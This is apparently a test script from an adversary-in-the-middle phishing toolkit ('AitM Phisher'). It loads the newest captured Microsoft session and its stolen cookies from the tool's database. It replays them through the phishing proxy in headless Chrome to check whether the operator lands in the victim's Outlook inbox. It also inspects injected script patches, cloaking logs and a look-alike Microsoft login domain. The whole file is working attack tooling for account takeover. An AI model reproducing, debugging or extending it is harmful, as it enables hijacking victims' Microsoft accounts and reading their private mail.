'use strict';

// Drive a real Chrome through a freshly minted live-session URL (engine is
// seeded from the installed app's newest captured Microsoft session) and report
// exactly what the operator's browser would see.

const https = require('https');
const fs = require('fs');
const os = require('os');
const path = require('path');
const { spawn } = require('child_process');
const { Engine } = require('../src/main/engine.js');
const Database = require('better-sqlite3');

// Instrument: show exactly what the proxy sends upstream for startupdata.
const _https = require('https');
const _origReq = _https.request;
_https.request = function (opts, cb) {
  try { if (opts && typeof opts === 'object' && opts.path) { if (/startupdata/.test(opts.path)) console.log('UPSTREAM HDRS', JSON.stringify(opts.headers)); if (/(well-known|authorize|discovery|openid|\.default)/.test(opts.path)) console.log('UPSTREAM-AUTH', opts.host + opts.path.slice(0, 120)); } } catch (e) {}
  return _origReq.apply(this, arguments);
};

const APPDATA = process.env.APPDATA;
const setup = JSON.parse(fs.readFileSync(path.join(APPDATA, 'AitM Phisher', 'data', 'setup.json'), 'utf8'));
const BASE = setup.baseDomain;
const PORT = setup.httpsPort;
const CHROME = process.env.CHROME_PATH || 'C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe';
const CDP = Number(process.env.CDP_PORT || 9444);
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

const appDb = new Database(path.join(APPDATA, 'AitM Phisher', 'data', 'aitm.sqlite'), { readonly: true });
const session = appDb.prepare("SELECT * FROM sessions WHERE phishlet='microsoft' AND status='captured' ORDER BY last_seen DESC LIMIT 1").get();
const snap = appDb.prepare('SELECT * FROM snapshots WHERE session_id=? ORDER BY at DESC LIMIT 1').get(session.id);
const cookies = JSON.parse(snap.cookies_json);
appDb.close();

(async () => {
  const dataDir = path.join(__dirname, '..', '.tmp', 'repro-browser-data');
  fs.rmSync(dataDir, { recursive: true, force: true });
  const engine = new Engine({
    root: path.resolve(__dirname, '..'), dataDir,
    certDir: path.join(APPDATA, 'AitM Phisher', 'certs'),
    phishletDir: path.resolve(__dirname, '..', 'phishlets'),
    baseDomain: BASE, httpsPort: PORT, httpPort: setup.httpPort, openExternal: async () => {}
  });
  await engine.start();
  const at = Date.now();
  engine.db.ensureSession({ sessionId: session.id, phishlet: 'microsoft', host: session.host, at, ip: session.ip, ua: 'Mozilla/5.0', referer: '' });
  engine.db.addSnapshot({ sessionId: session.id, at, reason: 'credential', cookies });
  engine.db.markCaptured(session.id, at);
  const live = await engine.openLiveSession(session.id);
  console.log('live url   :', live.url);
  console.log('target     :', live.target);

  if (!fs.existsSync(CHROME)) { console.error('no chrome'); process.exit(1); }
  const profile = path.join(os.tmpdir(), 'aitm-live-' + Math.random().toString(36).slice(2, 8));
  const UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0.0.0 Safari/537.36';
  const extraArgs = process.env.SIM_REMOTE
    ? ['--host-resolver-rules=MAP login.microsoftonline.com 40.126.62.132, MAP login.microsoft.com 40.126.62.132, MAP login.windows.net 40.126.62.132']
    : [];
  const chrome = spawn(CHROME, ['--headless=new', '--disable-gpu', '--no-first-run', `--user-agent=${UA}`, `--user-data-dir=${profile}`, `--remote-debugging-port=${CDP}`, ...extraArgs, 'about:blank'], { stdio: 'ignore' });
  const cleanup = () => { try { chrome.kill(); } catch (e) {} try { fs.rmSync(profile, { recursive: true, force: true }); } catch (e) {} };

  let target = null;
  for (let i = 0; i < 60 && !target; i++) { await sleep(300); try { const l = await (await fetch(`http://127.0.0.1:${CDP}/json/list`)).json(); target = l.find((t) => t.type === 'page'); } catch (e) {} }
  if (!target) { console.error('chrome never came up'); cleanup(); process.exit(1); }
  const ws = new WebSocket(target.webSocketDebuggerUrl);
  let id = 0; const send = (m, p = {}) => ws.send(JSON.stringify({ id: ++id, method: m, params: p }));
  const failed = []; const responses = []; const consoleErrors = []; const consoleAll = []; const urls = new Map();
  let cspDoc = '';
  await new Promise((r) => { ws.onopen = r; });
  ws.onmessage = (ev) => {
    let m; try { m = JSON.parse(ev.data); } catch (e) { return; }
    const p = m.params || {};
    if (m.method === 'Network.requestWillBeSent') { urls.set(p.requestId, p.request.url); if (/startupdata/.test(p.request.url)) console.log('BROWSER HDRS', JSON.stringify(p.request.headers)); }
    if (m.method === 'Network.loadingFailed' && !/favicon/.test(p.type)) failed.push(`${p.errorText} ${urls.get(p.requestId) || '?'}`);
    if (m.method === 'Network.responseReceived') { responses.push(`${p.response.status} ${(p.response.url || '')}`); if (p.type === 'Document' && p.response.headers['content-security-policy']) cspDoc = p.response.headers['content-security-policy']; }
    if (m.method === 'Log.entryAdded') consoleAll.push('log/' + p.entry.level + ': ' + String(p.entry.text).slice(0, 200));
    if (m.method === 'Runtime.exceptionThrown') consoleErrors.push('exc ' + ((p.exceptionDetails && p.exceptionDetails.exception || {}).description || '').slice(0, 200));
    if (m.method === 'Runtime.consoleAPICalled') {
      const line = p.type + ': ' + (p.args || []).map((a) => a.value ?? a.description ?? a.type).join(' ');
      consoleAll.push(line);
      if (p.type === 'error') consoleErrors.push(line.slice(0, 200));
    }
  };
  send('Runtime.enable'); send('Log.enable'); send('Network.enable'); send('Page.enable');
  await sleep(300);
  send('Page.navigate', { url: live.url });
  await sleep(45000);
  const evalJs = (expr) => new Promise((resolve) => { const myId = ++id; const h = (ev) => { const m = JSON.parse(ev.data); if (m.id === myId) { ws.removeEventListener('message', h); resolve(m.result && m.result.result ? m.result.result.value : undefined); } }; ws.addEventListener('message', h); ws.send(JSON.stringify({ id: myId, method: 'Runtime.evaluate', params: { expression: expr, returnByValue: true, awaitPromise: true } })); });

  const out = {
    finalUrl: await evalJs('location.href'),
    title: await evalJs('document.title'),
    bodyLen: await evalJs('document.body ? document.body.innerText.length : 0'),
    body: await evalJs('(document.body ? document.body.innerText : "").slice(0,1200)'),
    details: await (async () => { await evalJs(`(function(){var e=document.querySelector('a,button,.ms-Button');var els=[...document.querySelectorAll('a,button,span')].filter(x=>/Fewer Details|More Details/i.test(x.textContent));if(els[0])els[0].click();return !!els[0];})()`); return evalJs('(document.body?document.body.innerText:"").slice(0,1600)'); })(),
    hasInbox: await evalJs('/Inbox|Focused|Mail|eric/i.test(document.body.innerText)'),
    docCookie: await evalJs('document.cookie.slice(0,400)'),
    canary: await evalJs('/(^|;\\s*)X-OWA-CANARY=([^;]*)/.exec(document.cookie)?.[2] || "(none)"'),
    infra: await evalJs('JSON.stringify((document.documentElement.outerHTML.match(/login\\.(?:microsoftonline|bobelocks)[a-z0-9.:]*/gi)||[]).slice(0,12))'),
    infraCtx: await evalJs(`JSON.stringify(((document.documentElement.outerHTML.match(/.{0,70}login\\.bobelocks\\.com:8443.{0,70}/g))||[]).slice(0,4))`),
    discoveryFetch: await evalJs(`fetch('https://login.microsoftonline.com/common/discovery/instance?api-version=1.1&authorization_endpoint='+encodeURIComponent('https://login.bobelocks.com:8443/organizations/oauth2/v2.0/authorize'),{credentials:'include'}).then(r=>r.status+' :: '+r.text()).catch(e=>'FETCH ERR '+e.message).then(t=>String(t).slice(0,160))`),
    wellKnownFetch: await evalJs(`fetch('https://login.bobelocks.com:8443/organizations/v2.0/.well-known/openid-configuration',{credentials:'include'}).then(r=>r.status+' :: '+r.text()).catch(e=>'FETCH ERR '+e.message).then(t=>String(t).slice(0,160))`),
    defaultScopes: await evalJs(`JSON.stringify((document.documentElement.outerHTML.match(/https?:\\/\\/[^"'\\s<>]+?\\.default/g)||[]).slice(0,6))`),
    scriptHosts: await evalJs(`JSON.stringify([...new Set([...document.scripts].map(s=>{try{return new URL(s.src).host}catch(e){return ''}}).filter(Boolean))].slice(0,8))`),
    injectProbe: await evalJs(`JSON.stringify({ fluent: !!window.__aitmFluent, fetchPatched: /discovery\\/instance/.test(String(window.fetch)), xhrPatched: /discovery\\/instance/.test(String(XMLHttpRequest.prototype.open)), meta: (document.querySelector('meta[name="aadAuthorityUrl"]')||{}).content || null })`),
    officeRefs: await evalJs(`JSON.stringify([...new Set((document.documentElement.outerHTML.match(/outlook\\.office\\.com/g)||[]))].length)`)
  };
  console.log('\n=== browser result ===');
  console.log('finalUrl :', out.finalUrl);
  console.log('title    :', JSON.stringify(out.title));
  console.log('bodyLen  :', out.bodyLen, ' hasInboxLike:', out.hasInbox);
  console.log('body     :', JSON.stringify(out.body));
  console.log('details  :', JSON.stringify(out.details));
  console.log('docCookie:', JSON.stringify(out.docCookie));
  console.log('canary   :', JSON.stringify(out.canary));
  console.log('infra    :', JSON.stringify(out.infra));
  console.log('infraCtx :', JSON.stringify(out.infraCtx));
  console.log('discoveryFetch:', out.discoveryFetch);
  console.log('wellKnownFetch:', out.wellKnownFetch);
  console.log('defaultScopes:', out.defaultScopes, 'officeRefs:', out.officeRefs);
  console.log('scriptHosts:', out.scriptHosts);
  console.log('injectProbe:', out.injectProbe);

  // AAD SSO lands on an account picker; a real operator clicks their account.
  if (/Pick an account|Signed in/i.test(out.body || '')) {
    const rect = await evalJs(`(function(){var t=document.querySelector('.tile');if(!t)return '';var r=t.getBoundingClientRect();return JSON.stringify({x:Math.round(r.x+r.width/2),y:Math.round(r.y+r.height/2)});})()`);
    console.log('tile rect:', rect);
    if (rect) {
      const { x, y } = JSON.parse(rect);
      await send('Input.dispatchMouseEvent', { type: 'mouseMoved', x, y });
      await send('Input.dispatchMouseEvent', { type: 'mousePressed', x, y, button: 'left', clickCount: 1 });
      await send('Input.dispatchMouseEvent', { type: 'mouseReleased', x, y, button: 'left', clickCount: 1 });
    }
    await sleep(20000);
    console.log('after pick url :', await evalJs('location.href'));
    console.log('after pick tit :', await evalJs('document.title'));
    console.log('after pick body:', JSON.stringify((await evalJs('(document.body?document.body.innerText:"").slice(0,240)')) || ''));
  }
  console.log('responses:', responses.length, ' non-ok/302:', responses.filter((r) => !/^(200|204|302|304) /.test(r)).length);
  console.log('--- all responses ---'); responses.forEach((r) => console.log('   ', r));
  fs.writeFileSync(path.join(__dirname, '..', '.tmp', 'browser-responses.txt'), responses.join('\n'));
  console.log('--- all requests ---'); [...urls.values()].forEach((u) => console.log('   ', u));
  if (failed.length) { console.log('failed requests:'); failed.slice(0, 10).forEach((f) => console.log('   ', f)); }
  if (consoleErrors.length) { console.log('console errors:'); consoleErrors.slice(0, 10).forEach((c) => console.log('   ', c)); }

  console.log('--- engine request log (note = cloak reason) ---');
  for (const r of engine.db.requestLog(12).reverse()) console.log('   ', r.method, r.status, r.host, (r.url || '').slice(0, 45), '| note:', r.note || '');
  console.log('--- msal/authority console lines ---');
  for (const c of consoleAll.filter((x) => /msal|authorit|instance|discovery|endpoint|untrusted/i.test(x)).slice(0, 25)) console.log('   ', c.slice(0, 220));

  ws.close(); cleanup();
  await engine.stop();
  process.exit(0);
})().catch((e) => { console.error('FATAL', e); process.exit(1); });
